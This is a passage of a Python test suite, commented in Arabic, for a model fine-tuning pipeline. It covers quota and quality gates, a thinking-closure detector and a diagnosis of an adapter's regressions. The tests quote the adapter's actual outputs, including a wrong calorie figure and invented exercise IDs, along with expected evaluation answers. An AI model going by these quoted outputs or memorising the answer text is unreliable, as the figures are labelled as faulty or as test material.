    deferred = {"EVAL-v0-001": {"num_score_before": 0.583, "num_score_after": None,
                                "verdict_before": None, "verdict_after": None,
                                "safety_before": True, "safety_after": None,
                                "lang_match_before": True, "lang_match_after": None,
                                "truncated_after": None, "empty_after": None}}
    ok = ok and mlib.quality_acceptance(deferred) is None
    ok = ok and mlib.quality_acceptance({}) is None
    # (4) النواة موصولة: بوابة + حكم أعلى + رفض صريح بلا خفض معيار
    ok = ok and "mlib.quality_acceptance(" in k \
        and 'ev["round_acceptance"] = round_acceptance' in k \
        and "round_acceptance = bool(training_pass and quality_pass)" in k \
        and "رُفض محول الجولة" in k \
        and "لا خفض معيار لتسهيل القبول" in k \
        and '"top_level_verdict": "round_acceptance"' in k
    check("M3C-T26 (دفعة 42) بوابة قبول جودة الجولة: صفر تراجع رقمي/حكم/سلامة/لغة + صفر بتر + صفر غياب إجابة (أبواب مفصولة لا توازن — التراجع الواحد يُرفض وحده) · القياس البعدي الغائب = لا قبول (فشل مغلق) · النواة تربط round_acceptance = training_pass AND quality_pass وترفض صراحة عند فشل الجودة بلا خفض معيار", bool(ok))


def t27_coordinator_live_quota_gate():
    """M3C-T27 — (دفعة 42) بوابة الحصة الحية في منسّق التدريب (فاشلة-مغلقة قبل
    أي دفع): الحصة تُقرأ فعليًا قبل الدفع (تعذر القراءة = خروج أحمر لا تحذيرًا)،
    والمتبقي المحسوب دون وحدة العمل المفيدة (510د/60 + 0.25 = 8.75 GPU-س) يمنع
    الدفع بإيصال مكتوب، ووضع الجمع يتخطى البوابة بنيويًا (الجمع لا يستهلك
    حصة)، ووضع الفحص --gate-only يقرأ ويكتب الإيصال بلا دفع."""
    coord = read(COORD)
    ok = True
    # (1) البوابة موجودة وتُقرأ فعليًا قبل الدفع — فشل القراءة خروج أحمر
    ok = ok and "api.quota_view()" in coord \
        and "لا دفع جلسة تدريب بلا إيصال حصة فعلي" in coord
    # (2) عتبة وحدة العمل المفيدة 8.75 (ميزانية الجلسة 510د + هامش 0.25)
    ok = ok and '"--min-quota-hrs", type=float, default=8.75' in coord \
        and "TIME_BUDGET_MIN=510" in coord
    # (3) المتبقي المحسوب = المجموع − المستخدم − المحجوز، والبوابة تكتب إيصالًا
    ok = ok and 'gpu["total_hrs"] - gpu["used_hrs"] - gpu["reserved_hrs"]' in coord \
        and "train-quota-gate.json" in coord \
        and "gate_pass" in coord
    # (4) دون العتبة: خروج أحمر بلا دفع (النمط المعتمد في منسق T3)
    ok = ok and "لا دفع الآن" in coord
    # (5) وضع الجمع يتخطى البوابة بنيويًا (الجمع لا يستهلك حصة)
    ok = ok and "بوابة الحصة متخطاة بنيويًا" in coord
    # (6) وضع الفحص فقط يقرأ ويكتب بلا دفع
    ok = ok and '"--gate-only"' in coord and "لا دفع — الإيصال مكتوب" in coord
    # (7) توافق النواة: ميزانية الجلسة 510د ≤ عتبة البوابة (8.5 + هامش)
    k = read(KERNEL)
    ok = ok and "TIME_BUDGET_MIN = 510" in k
    check("M3C-T27 (دفعة 42) بوابة الحصة الحية في منسّق التدريب: قراءة فعلية فاشلة-مغلقة قبل الدفع (فشل القراءة = أحمر لا تحذيرًا) · عتبة وحدة العمل المفيدة 8.75 GPU-س (ميزانية الجلسة 510د + هامش 0.25) · دونها إيصال مكتوب وخروج أحمر بلا دفع · الجمع يتخطى البوابة بنيويًا (لا استهلاك حصة) · --gate-only فحص بلا دفع", bool(ok))


def t28_collect_only_bypasses_quota_read_and_gate():
    """M3C-T28 — (دفعة 43 — إصلاح خلل المراجعة المستقلة قبل إطلاق الجولة 3):
    كان استدعاء api.quota_view() يحدث قبل تفرع collect_only فتعذّر قراءة
    الحصة يوقف الجمع رغم أن جمع مخرجات نواة قائمة لا يستهلك GPU ولا يحتاج
    واجهة الحصة أصلًا — الإثبات السلوكي الدائم بعميل Kaggle وهمي بلا شبكة
    ولا أسرار (نفس عدة T22): (أ) الجمع ينجح دون قراءة حصة قبله أبدًا:
    collect_only مع عميل يرمي في quota_view = ترتيب الأحداث مثبت
    (status ← output ← quota: أول قراءة حصة ممكنة هي قراءة ما بعد الجمع
    للسجل فقط وتعذّرها تحذير لا فشلًا)، تنزيل مخرجات النواة القائمة، كتابة
    الدليل، وخروج 0 — حتى عند تعذر واجهة الحصة كليًا؛
    (ب) الدفع التدريبي يُمنع فاشلًا-مغلقًا عند تعذر قراءة الحصة: وضع الدفع
    مع الرمي = خروج أحمر وصفر دفع نواة وصفر إيصال؛ (ج) البوابة الحية باقية
    دون خفض معيار على الدفع التدريبي وحده: قراءة ناجحة بمتبقٍ 5.0 دون
    العتبة 8.75 = خروج أحمر بإيصال gate_pass=false وصفر دفع، وقراءة ناجحة
    بمتبقٍ 30.0 تجيز الدفع فعليًا (push_calls=1)؛ (د) --gate-only يقرأ
    ويكتب الإيصال بلا دفع."""
    import shutil
    import tempfile
    import time as _time_mod
    import types
    import urllib.request
    import m3_canary_push_run as coord

    base = tempfile.mkdtemp(prefix="m3c-t28-")
    real_urlopen = urllib.request.urlopen
    real_time_fn, real_sleep = _time_mod.time, _time_mod.sleep
    argv_backup = sys.argv[:]
    mods_backup = {k: sys.modules.get(k) for k in
                   ("kaggle", "kaggle.api", "kaggle.api.kaggle_api_extended")}

    class _Resp:
        def __init__(self, payload):
            self._p = payload

        def read(self):
            return json.dumps(self._p).encode()

        def __enter__(self):
            return self

        def __exit__(self, *a):
            return False

    class _FakeApi:
        """عميل وهمي: quota_mode = raise (واجهة الحصة متعذرة) / low / ok."""

        def __init__(self, status_seq=(), quota_mode="ok"):
            self.status_seq = list(status_seq)
            self.quota_mode = quota_mode
            self.quota_calls = 0
            self.push_calls = 0
            self.output_calls = 0
            self.events = []

        def authenticate(self):
            pass

        def quota_view(self):
            self.quota_calls += 1
            self.events.append("quota")
            if self.quota_mode == "raise":
                raise RuntimeError("واجهة الحصة متعذرة (محاكاة)")

            class _Dur:
                def __init__(self, hrs):
                    self._hrs = hrs

                def total_seconds(self):
                    return self._hrs * 3600

            used = 25.0 if self.quota_mode == "low" else 0.0

            class _Q:
                pass
            gpu = _Q()
            gpu.time_used = _Dur(used)
            gpu.time_reserved = _Dur(0.0)
            gpu.total_time_allowed = _Dur(30.0)
            tpu = _Q()
            tpu.time_used = _Dur(0.0)
            tpu.time_reserved = _Dur(0.0)
            tpu.total_time_allowed = _Dur(20.0)
            q = _Q()
            q.gpu_quota = gpu
            q.tpu_quota = tpu
            q.quota_refresh_time = "2026-12-26T00:00:00Z"
            return q

        def kernels_status(self, ref):
            self.events.append("status")
            name = self.status_seq.pop(0) if self.status_seq else "QUEUED"

            class R:
                pass
            r = R()

            class _St:
                pass
            st = _St()
            st.name = name
            r.status = st
            r.failure_message = ""
            return r

        def kernels_output(self, ref, path=None, force=False):
            self.output_calls += 1
            self.events.append("output")
            return ([os.path.join(path, "m3-canary-jais32b.log")], None)

        def kernels_push(self, kdir):
            class P:
                version_number = 99
                url = "https://www.kaggle.com/code/testuser/m3-canary-jais32b"
                error = None
            self.push_calls += 1
            self.events.append("push")
            return P()

    def _run(argv, status_seq=(), quota_mode="ok", clock0=1_700_000_000):
        fake = _FakeApi(status_seq, quota_mode)
        kag = types.ModuleType("kaggle")
        api_pkg = types.ModuleType("kaggle.api")
        ext = types.ModuleType("kaggle.api.kaggle_api_extended")
        ext.KaggleApi = lambda: fake
        kag.api = api_pkg
        api_pkg.kaggle_api_extended = ext
        sys.modules["kaggle"] = kag
        sys.modules["kaggle.api"] = api_pkg
        sys.modules["kaggle.api.kaggle_api_extended"] = ext
        clock = {"t": clock0}
        _time_mod.time = lambda: clock["t"]
        _time_mod.sleep = lambda s: clock.__setitem__("t", clock["t"] + s)
        urllib.request.urlopen = lambda req, timeout=60: _Resp(
            {"tags": ["license:apache-2.0"], "sha": "deadbeef", "gated": False})
        sys.argv = ["m3_canary_push_run.py"] + argv
        code = 0
        try:
            coord.main()
        except SystemExit as e:
            code = e.code if isinstance(e.code, int) else 1
        finally:
            sys.argv = argv_backup
            for k, v in mods_backup.items():
                if v is None:
                    sys.modules.pop(k, None)
                else:
                    sys.modules[k] = v
            urllib.request.urlopen = real_urlopen
            _time_mod.time, _time_mod.sleep = real_time_fn, real_sleep
        return code, fake

    ok = True
    try:
        # (أ) الجمع ينجح دون أي قراءة حصة (واجهة الحصة متعذرة كليًا)
        out_a = os.path.join(base, "a")
        code_a, fake_a = _run(
            ["--kaggle-user", "testuser", "--download-dir", out_a,
             "--collect-only", "--max-wait-minutes", "10",
             "--job-started-epoch", "1700000000"],
            status_seq=["COMPLETE"], quota_mode="raise")
        ev_a = os.path.join(out_a, "kaggle-run-evidence.json")
        # لا قراءة حصة قبل الجمع أبدًا: الترتيب المثبت status ← output ← quota
        # (القراءة الوحيدة إن حدثت هي قراءة ما بعد الجمع للسجل فقط — ترمي
        # فتُعامل تحذيرًا) — وهذا هو جوهر إصلاح الخلل (كانت القراءة قبل التفرع)
        ok = ok and code_a == 0 and fake_a.quota_calls <= 1 \
            and fake_a.push_calls == 0 and fake_a.output_calls == 1 \
            and fake_a.events == ["status", "output", "quota"] \
            and os.path.isfile(ev_a)
        if os.path.isfile(ev_a):
            with open(ev_a, encoding="utf-8") as f:
                ev = json.load(f)
            ok = ok and ev.get("status") == "COMPLETE" \
                and ev.get("collect_only") is True \
                and ev.get("quota_before") is None
        # (ب) الدفع التدريبي يُمنع عند تعذر قراءة الحصة (فشل مغلق بلا دفع)
        out_b = os.path.join(base, "b")
        code_b, fake_b = _run(
            ["--kaggle-user", "testuser", "--download-dir", out_b,
             "--monitor-only", "--max-wait-minutes", "10",
             "--job-started-epoch", "1700000000"],
            status_seq=["COMPLETE"], quota_mode="raise")
        ok = ok and code_b != 0 and fake_b.quota_calls == 1 \
            and fake_b.push_calls == 0 and fake_b.output_calls == 0 \
            and not os.path.isfile(os.path.join(out_b, "train-quota-gate.json")) \
            and not os.path.isfile(os.path.join(out_b, "kaggle-run-evidence.json"))
        # (ج) قراءة ناجحة دون العتبة: إيصال مكتوب وخروج أحمر بلا دفع
        out_c = os.path.join(base, "c")
        code_c, fake_c = _run(
            ["--kaggle-user", "testuser", "--download-dir", out_c,
             "--monitor-only", "--max-wait-minutes", "10",
             "--job-started-epoch", "1700000000"],
            status_seq=["COMPLETE"], quota_mode="low")
        gate_c = os.path.join(out_c, "train-quota-gate.json")
        ok = ok and code_c != 0 and fake_c.push_calls == 0 and os.path.isfile(gate_c)
        if os.path.isfile(gate_c):
            with open(gate_c, encoding="utf-8") as f:
                g = json.load(f)
            ok = ok and g.get("gate_pass") is False \
                and g.get("remaining_hrs") == 5.0 \
                and g.get("min_useful_hrs") == 8.75
        # (د) قراءة ناجحة متسعة: الدفع يجري (البوابة لا تمنع الدفع المشروع)
        out_d = os.path.join(base, "d")
        code_d, fake_d = _run(
            ["--kaggle-user", "testuser", "--download-dir", out_d,
             "--monitor-only", "--max-wait-minutes", "10",
             "--job-started-epoch", "1700000000"],
            status_seq=["COMPLETE"], quota_mode="ok")
        gate_d = os.path.join(out_d, "train-quota-gate.json")
        ok = ok and code_d == 0 and fake_d.push_calls == 1 \
            and fake_d.quota_calls == 1 and fake_d.output_calls == 0 \
            and os.path.isfile(gate_d)
        if os.path.isfile(gate_d):
            with open(gate_d, encoding="utf-8") as f:
                g = json.load(f)
            ok = ok and g.get("gate_pass") is True and g.get("remaining_hrs") == 30.0
        # (هـ) --gate-only: قراءة وإيصال بلا دفع
        out_e = os.path.join(base, "e")
        code_e, fake_e = _run(
            ["--kaggle-user", "testuser", "--download-dir", out_e,
             "--gate-only", "--max-wait-minutes", "10",
             "--job-started-epoch", "1700000000"],
            status_seq=["COMPLETE"], quota_mode="ok")
        ok = ok and code_e == 0 and fake_e.push_calls == 0 \
            and os.path.isfile(os.path.join(out_e, "train-quota-gate.json"))
    finally:
        shutil.rmtree(base, ignore_errors=True)
    check("M3C-T28 (دفعة 43) إصلاح خلل المراجعة المستقلة: الجمع (collect_only) "
          "يتجاوز قراءة الحصة وبوابتها بالكامل (لا قراءة حصة قبل الجمع أبدًا — "
          "ترتيب الأحداث المثبت status ← output ← quota: القراءة الوحيدة بعد "
          "اكتمال التنزيل للسجل فقط وتعذّرها تحذير · تنزيل ودليل وخروج 0 حتى "
          "عند تعذر واجهة الحصة كليًا — quota_before=null في الدليل) · "
          "الدفع التدريبي يُمنع فاشلًا-مغلقًا عند "
          "تعذر قراءة الحصة (خروج أحمر · صفر دفع · صفر إيصال) · البوابة الحية "
          "باقية دون خفض معيار: متبقٍ 5.0 دون 8.75 = إيصال gate_pass=false "
          "وخروج أحمر بلا دفع، ومتبقٍ 30.0 يجيز الدفع فعليًا (push_calls=1) · "
          "--gate-only يقرأ ويكتب بلا دفع", bool(ok))


def t29_immediate_closure_detector_matches_generation_reality():
    """M3C-T29 — (دفعة 44 — تشخيص الجولة 3، التشغيل 50812373188 على الالتزام
    d2bb98b): نمط إغلاق التفكير الفوري IFM_THINK_EMPTY_RE كان ميتًا عمليًا —
    يوجب أن يبدأ الخام بوسم الفتح <ifm|think> ثم وسم الإغلاق، لكن قالب محادثة
    Jais عند التوليد يستهلك وسم الفتح ضمن الموجِّه (generation prompt) فيبدأ
    خام التوليد دائمًا بعد وسم الفتح — فلا يمكن للخام أن يطابق النمط القديم
    أبدًا (البرهان: أدلة الجولة 3 — immediate_closure_n=0 بينما 20/20 من
    مخرجات البطارية البعدية تبدأ خامها بوسم الإغلاق مباشرة ووسيط طول الخام
    انهار 3398→219 حرفًا). الإصلاح الأدنى: قبول وسم الإغلاق في البداية مع
    بقاء الصيغة الكاملة مقبولة — والاختبار يثبّت بالنصوص الفعلية من أدلة
    التشغيل 50812373188 (المحفوظة في artifact التشغيل) أن: (أ) خام مخرجات
    المحول البعدية يُلتقط الآن (توقيع إعدام التفكير بدفعة 32)؛ (ب) خام
    الأساس القبلي بتفكير حي لا يُلتقط (لا إنذار كاذب)؛ (ج) الصيغة الكاملة
    القديمة تبقى مقبولة (توافق خلفي)؛ (د) think_liveness_summary يحصيها
    سلوكيًا في immediate_closure_n."""
    import m3_canary_lib as mlib

    # خام فعلي من أدلة التشغيل 50812373188 (الذراع البعدية، بعد-التدريب):
    # تبدأ بوسم الإغلاق مباشرة — إغلاق تفكير فوري بلا محتوى تفكير.
    after_raw_002 = ("</ifm|think>بمعادلة Mifflin-St Jeor: معدل الأيض الأساسي 1290 سعرة، "
                     "والإنفاق اليومي الكلي 1547 سعرة، وهدف السعرات اليومية 1547 سعرة. "
                     "التوزيع الافتتاحي (بروتين 30% / كارب 40% / دهون 30% — يسميه المصدر "
                     "40/30/30): بروتين 116 غ، كربوهيدرات 155 غ، دهون 52 غ.<|ifm|im_end|>")
    after_raw_055 = ("</ifm|think>كل تمرين في الخطة يربط بمكتبة تمارين الموقع بمعرفها (id) — "
                     "مثل: Chest Fly (Machine) (id 1001)، وBench Press (id 1)، وSquat (id 21) — "
                     "ليفتح صفحة التمرين التي تعرض الوصف والعضلات الأساسية والمساعدة "
                     "والمعدات والخطوات.<|ifm|im_end|>")
    # خام فعلي قبلي (الأساس بلا محول): تفكير حي طويل — لا إغلاق فوري.
    before_raw_probe = ("The user is a 28-year-old male, 85 kg, 178 cm, with a "
                        "sedentary office job but walks daily. He wants to lose "
                        "weight. I need to calculate his Total Daily Energy "
                        "Expenditure (TDEE) based on a \"moderate\"")

    ok = mlib.IFM_THINK_EMPTY_RE.match(after_raw_002) is not None
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match(after_raw_055) is not None
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match("  \n</ifm|think>نص") is not None
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match("<ifm|think>  </ifm|think>ج") is not None  # الصيغة الكاملة القديمة
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match("<ifm|think_faster></ifm|think_faster>ج") is not None
    # لا إنذار كاذب: تفكير حي لا يُلتقط
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match(before_raw_probe) is None
    ok = ok and mlib.IFM_THINK_EMPTY_RE.match(
        "خطوة 1 — حساب الأيض: 10×60+6.25×165−5×25−161 = 1345</ifm|think>الجواب") is None
    # سلوكيًا في الملخص: صفوف بأوسام think_leak وraw مأخوذة من البنية الفعلية
    rows = [
        {"raw": after_raw_002, "raw_len": len(after_raw_002),
         "finish_reason": "stop", "think_leak": True},
        {"raw": after_raw_055, "raw_len": len(after_raw_055),
         "finish_reason": "stop", "think_leak": True},
        {"raw": before_raw_probe, "raw_len": len(before_raw_probe),
         "finish_reason": "stop", "think_leak": True},
    ]
    s = mlib.think_liveness_summary(rows)
    ok = ok and s["n"] == 3 and s["immediate_closure_n"] == 2 \
        and s["think_tagged_n"] == 3 and s["truncated_n"] == 0
    # ساكن: النمط الجديد في المكتبة يقبل وسم الإغلاق في البداية (المصدر)
    src = read(LIB)
    ok = ok and "(?:<ifm\\|think" in src and "^\\s*(?:" in src
    check("M3C-T29 كاشف إعدام التفكير يطابق واقع التوليد (دفعة 44 — تشخيص "
          "الجولة 3/50812373188): خام التشغيل الفعلي يبدأ بوسم الإغلاق لأن "
          "القالب يستهلك وسم الفتح في الموجِّه — النمط القديم رصد صفرًا رغم "
          "إغلاق فوري في 20/20 مخرجًا بعديًا (وسيط الخام 3398→219) — الإصلاح "
          "يقبل وسم الإغلاق بالبداية مباشرة ويثبّت بالنصوص الفعلية: البعدي "
          "يُلتقط والقبلي بتفكير حي لا يُلتقط والصيغة الكاملة القديمة باقية "
          "وthink_liveness_summary يحصيها سلوكيًا (2/3 في عينة الإثبات)",
          bool(ok))


def t30_round3_regressions_root_cause():
    """M3C-T30 — (دفعة 44 — تشخيص الجولة 3، التشغيل 50812373188): السبب
    الجذري لرفض المحول (بوابتا Q1/Q2) مثبّتًا بالبيانات الملتزمة والأدلة
    الفعلية — قراءة-فقط حتمية بلا GPU ولا شبكة:

    (أ) EVAL-v0-002 (Q1 التراجع الرقمي 0.8333→0.5): عينة التدريب الحتمية
        (2000 من 5562) تحوي 958 سجلًا بلا حقل تفكير (FOOD/EX/PLAN/PROG)
        تُحقن think=\"\" فتُدرَّب إغلاق التفكير فورًا — و173 سجلًا بإجابة
        قالب السعرات الحرفي نفسه؛ والمخرج البعدي الفعلي يطابق القالب حرفيًا
        برقم BMR أول خاطئ (1290 بدل 1345) تُشتق منه بقية الأرقام اتساقيًا
        (الماكروز 116/155/52 من 1547) — بينما الأساس حلها بحساب صريح.
    (ب) EVAL-v0-055 (Q2 التراجع في الحكم True→False): آلية verdict_check
        تصنع want=accept من «مطابق» داخل نص سياسة (لا نص حكم) ومرّر الأساس
        عرضًا بكلمة «الصحيحة» في سياق وصفي، والمخرج البعدي لا يحوي كلمة
        قبول فيصفر — ومعرفات المكتبة المذكورة فيه (1001/1/21 · Chest Fly)
        لا وجود لها في مجموعة v0.3 كاملة (اختراع)، والحالة الحكمية الحقيقية
        النظيرة EVAL-v0-138 (مرفوض:) تعمل كما صُممت — التراجع حقيقي في
        المضمون (اختراع مدخلات) بآلية قياس هشة موثقة.
    (ج) القياس أُعيد إنتاجه بكود المستودع نفسه على النصوص الفعلية:
        num_recall يعيد 10/12 قبل و6/12 بعد بالضبط."""
    import glob as _glob
    import re as _re
    import m2_run_battery as runner
    import m3_canary_lib as mlib

    # ---- النصوص الفعلية من أدلة التشغيل 50812373188 (نص الحالة من البطارية
    # الملتزمة ومخرجا الأساس والمحول من أرشيف artifact التشغيل) ----
    exp002 = ("بمعادلة Mifflin-St Jeor: معدل الأيض الأساسي 1345 سعرة، والإنفاق "
              "اليومي الكلي 1614 سعرة، وهدف السعرات اليومية 1614 سعرة. التوزيع "
              "الافتتاحي (بروتين 30% / كارب 40% / دهون 30% — يسميه المصدر "
              "40/30/30): بروتين 121 غ، كربوهيدرات 161 غ، دهون 54 غ.")
    out002_base = (
        "لحساب احتياجك اليومي من السعرات الحرارية بدقة، سنستخدم معادلة "
        "\"ميفلين-سانت جيور\" (Mifflin-St Jeor)، وهي المعادلة الأكثر دقة حالياً:\n\n"
        "**1. حساب معدل الأيض الأساسي (BMR):**\n"
        "المعادلة للنساء: (10 × الوزن) + (6.25 × الطول) - (5 × العمر) - 161\n"
        "(10 × 60) + (6.25 × 165) - (5 × 25) - 161\n"
        "600 + 1031.25 - 125 - 161 = **1345 سعرة حرارية تقريباً.**\n\n"
        "**2. حساب إجمالي استهلاك الطاقة اليومي (TDEE):**\n"
        "بما أن مستوى نشاطك \"خامل\" (لا تمارسين نشاطاً بدنياً أو تمارسين نشاطاً "
        "خفيفاً جداً)، نضرب الناتج في معامل 1.2.\n1345 × 1.2 = **1614 سعرة حرارية.**\n\n"
        "**النتيجة النهائية:**\nلتحقيق هدف **تثبيت الوزن**، يجب أن يكون استهلاكك "
        "اليومي في حدود **1614 سعرة حرارية**.\n\n"
        "**نصائح إضافية لتثبيت الوزن:**\n* **توزيع الماكروز:** لضمان ثبات الوزن "
        "والحفاظ على الكتلة العضلية، يفضل توزيع سعراتك كالتالي: 40% كربوهيدرات، "
        "30% بروتين، و30% دهون صحية.\n* **شرب الماء:** تأكدي من شرب كمية كافية "
        "من الماء (حوالي 2-3 لتر يومياً) لأن الجفاف قد يؤثر على عملية التمثيل "
        "الغذائي.\n* **النشاط البدني:** بما أن نشاطك خامل، فإن إضافة مشي بسيط "
        "(20-30 دقيقة) يومياً سيساعد في تحسين صحتك العامة.")
    out002_adapter = (
        "بمعادلة Mifflin-St Jeor: معدل الأيض الأساسي 1290 سعرة، والإنفاق اليومي "
        "الكلي 1547 سعرة، وهدف السعرات اليومية 1547 سعرة. التوزيع الافتتاحي "
        "(بروتين 30% / كارب 40% / دهون 30% — يسميه المصدر 40/30/30): بروتين "
        "116 غ، كربوهيدرات 155 غ، دهون 52 غ.")
    exp055 = ("مطابقة صادقة فقط على أدلة الرموز (تغطية ≥0.6 برمزين متطابقين على "
              "الأقل أو إصابة رمز واحد مضبوطة)؛ الحركة غير المطابقة تظهر سطرًا "
              "عاديًا — لا يُختلق مدخل مكتبة أو صورة أو رابط أبدًا.")
    out055_base = (
        "يتم الربط بين تمارين الخطة ومكتبة التمارين في الموقع من خلال آلية تقنية "
        "تعتمد على **\"المعرف الفريد\" (Unique ID)**، وذلك لضمان كفاءة النظام "
        "وسهولة تحديث البيانات. إليك تفصيل كيفية عمل هذه العملية:\n\n"
        "**1. المعرف الفريد (Unique ID):**\nكل تمرين موجود في \"مكتبة التمارين\" "
        "يمتلك رمزاً تعريفياً فريداً (مثلاً: Exercise_ID_123).\n\n"
        "**3. الاستدعاء الديناميكي (Dynamic Fetching):**\nعندما يفتح المستخدم "
        "خطته التدريبية على الموقع أو التطبيق، يقوم النظام بالآتي:\n* يقرأ قائمة "
        "معرفات التمارين الموجودة في الخطة.\n* يذهب إلى \"مكتبة التمارين\" لجلب "
        "كافة التفاصيل المرتبطة بكل معرف (مثل: عرض فيديو التمرين، شرح الطريقة "
        "الصحيحة، وتحديد المجموعات والتكرارات).")
    out055_adapter = (
        "كل تمرين في الخطة يربط بمكتبة تمارين الموقع بمعرفها (id) — مثل: "
        "Chest Fly (Machine) (id 1001)، وBench Press (id 1)، وSquat (id 21) — "
        "ليفتح صفحة التمرين التي تعرض الوصف والعضلات الأساسية والمساعدة "
        "والمعدات والخطوات.")
    exp138 = ("مرفوض: لهجة عامية (عشان، كتير، مش) — الدستور يلزم بالعربية الفصحى "
              "الحديثة السهلة للجمهور العربي كافة.")

    ok = True
    # (ج) إعادة إنتاج الدرجات بكود المستودع نفسه — بايت-ببايت
    s_base, m_base, t_base = runner.num_recall(exp002, out002_base)
    s_adpt, m_adpt, t_adpt = runner.num_recall(exp002, out002_adapter)
    ok = ok and abs(s_base - 10 / 12) < 1e-9 and (m_base, t_base) == (10, 12)
    ok = ok and abs(s_adpt - 6 / 12) < 1e-9 and (m_adpt, t_adpt) == (6, 12)
    # الحساب المرجعي: BMR الصحيح 1345 والمحول كتب 1290 وماكروزه مشتقة من 1547
    ok = ok and round(10 * 60 + 6.25 * 165 - 5 * 25 - 161) == 1345
    ok = ok and (round(1547 * .30 / 4), round(1547 * .40 / 4), round(1547 * .30 / 9)) == (116, 155, 52)
    # المخرج البعدي يطابق قالب إجابات DER الحرفي والقبلي لا يطابقه
    tmpl = _re.compile(r"بمعادلة Mifflin-St Jeor: معدل الأيض الأساسي \d+ سعرة، "
                       r"والإنفاق اليومي الكلي \d+ سعرة، وهدف السعرات اليومية \d+ سعرة\. "
                       r"التوزيع الافتتاحي \(بروتين 30% / كارب 40% / دهون 30% — "
                       r"يسميه المصدر 40/30/30\): بروتين \d+ غ، كربوهيدرات \d+ غ، دهون \d+ غ\.")
    ok = ok and tmpl.search(out002_adapter) and not tmpl.search(out002_base)

    # (ب) آلية الحكم على النصوص الفعلية
    w, g_base = runner.verdict_check(exp055, out055_base)
    w2, g_adpt = runner.verdict_check(exp055, out055_adapter)
    ok = ok and w == "accept" and g_base == "accept" and g_adpt is None
    ok = ok and "صحيح" in out055_base and "مطابق" in exp055[:40]  # مصدر التطابقين العرضيين
    # الحالة الحكمية الحقيقية النظيرة تعمل كما صُممت (عقد التصميم سليم)
    ok = ok and runner.verdict_check(exp138, "مرفوض: النص عامي") == ("reject", "reject")

    # (أ) تركيبة عينة التدريب الحتمية من بيانات v0.3 الملتزمة — إعادة الحساب
    ds_dir = os.path.join(ROOT, "datasets", "v0.3")
    records = []
    for f in sorted(_glob.glob(os.path.join(ds_dir, "sft-*.jsonl"))):
        for line in open(f, encoding="utf-8"):
            if line.strip():
                records.append(json.loads(line))
    sample = mlib.deterministic_sample(records, 2000)
    ok = ok and len(records) == 5562 and len(sample) == 2000
    tf = ("think", "reasoning", "reasoning_content", "think_fast", "think_faster")
    no_think = 0
    tmpl_n = 0
    for r in sample:
        a = next((m for m in r.get("messages", []) if m.get("role") == "assistant"), None)
        if a is None:
            continue
        if not any(k in a for k in tf):
            no_think += 1
        elif tmpl.search(str(a.get("content", ""))):
            tmpl_n += 1
    ok = ok and no_think == 958      # إشارة إغلاق التفكير الفوري (think="")
    ok = ok and tmpl_n == 173         # عائلة قالب السعرات نفسه
    # الفصل الصارم الحرفي سليم (لا تلوث نصيًا بالبطارية)
    prot_texts, prot_ids = mlib.protected_texts(BATTERY, PROBES)
    ok = ok and len(mlib.exclusion_violations(records, prot_texts, prot_ids)) == 0
    # فجوة تغطية مكتبة التمارين: صفر سجلات في المجموعة كلها
    def _rec_text(r):
        return "\n".join(str(m.get("content", "")) for m in r.get("messages", []) or [])
    n_lib = sum(1 for r in records if _re.search(r"مكتبة تمارين|مكتبة التمارين", _rec_text(r)))
    n_cf = sum(1 for r in records if _re.search(r"chest fly", _rec_text(r), _re.I))
    n_ids = sum(1 for r in records if _re.search(r"\(id \d+\)", _rec_text(r)))
    ok = ok and n_lib == 0 and n_cf == 0 and n_ids == 0
    check("M3C-T30 السبب الجذري لرفض محول الجولة 3 (دفعة 44 — تشخيص "
          "50812373188/d2bb98b بالبيانات الملتزمة، قراءة-فقط): (Q1/EVAL-v0-002) "
          "عينة التدريب الحتمية تحوي 958 سجلًا بلا تفكير (يُحقن think=\"\" "
          "فيتدرب الإغلاق الفوري) و173 سجلًا بقالب السعرات الحرفي نفسه، "
          "والمخرج البعدي الفعلي يطابق القالب برقم أول خاطئ 1290 بدل 1345 "
          "وماكروزه مشتقة اتساقيًا من 1547، والدرجات تُعاد إنتاجها بكود "
          "العدّاء نفسه 10/12→6/12 والأساس حلها بحساب صريح (القالب لا يطابق "
          "مخرجه) — (Q2/EVAL-v0-055) آلية الحكم صنعت want=accept من «مطابق» "
          "بنص سياسة ومرّرت الأساس عرضًا بـ«الصحيحة» الوصفية وصفرت المحول "
          "بلا كلمة قبول، ومعرفات المكتبة بالمخرج (1001/1/21 · Chest Fly) "
          "مختلقة لا وجود لها في مجموعة v0.3 كاملة (اختراع يخالف قانون "
          "الحالة)، والحالة الحقيقية النظيرة EVAL-v0-138 تعمل كما صُممت، "
          "والفصل الصارم الحرفي سليم (صفر انتهاكات — لا تلوثًا نصيًا)",
          bool(ok))


def t31_think_capped_sample_fix():
    """M3C-T31 — (دفعة 45 — أمر المالك للجولة التالية) سقف حصة السجلات
    الفارغة التفكير في عينة التدريب ≤ 20%: المعالجة «أ» من معالجة الدفعة 44
    المقترحة، المدعومة بالتشخيص M3C-T30 (47.9% من عينة الجولة 3 بلا حقل
    تفكير يُحقن فيها think="" فيتدرب النموذج إغلاق التفكير الفوري — 20/20
    بطارية و4/4 مجسات تبدأ خامها بوسم الإغلاق ووسيط الخام 3398→219).
    الدالة الصرفة حتمية بايت-ببايت ومستوفية للسقف، وحوافها الموثقة تُختبر
    سلوكيًا، والبيانات الملتزمة v0.3 نفسها تُطبَّق عليها: 400/2000 فارغًا
    (20.0%) بعد أن كانت 958/2000 (47.9%) — بلا أي مساس لملفات المزيج
    (بصمات MANIFEST باقية) وبلا تداخل مع معرفات البطارية/المجسات."""
    import m3_canary_lib as mlib
    ok = True
    # (أ) بيانات اصطناعية: 80 سجلًا بتفكير + 20 بلا تفكير؛ عينة 50 بسقف 20%
    recs = []
    for i in range(100):
        rec = {"id": f"R{i:03d}", "messages": [
            {"role": "user", "content": "س"},
            {"role": "assistant", "content": "ج"}]}
        if i % 5 == 0:
            recs.append(rec)                      # بلا حقل تفكير إطلاقًا
        else:
            rec["messages"][1]["think"] = "تفكير حقيقي"
            recs.append(rec)
    s1 = mlib.think_capped_sample(recs, 50, 0.2)
    s2 = mlib.think_capped_sample(recs, 50, 0.2)
    empty_n = sum(1 for r in s1 if not mlib.record_has_real_thinking(r))
    think_n = sum(1 for r in s1 if mlib.record_has_real_thinking(r))
    ok = ok and [r["id"] for r in s1] == [r["id"] for r in s2]   # حتمية
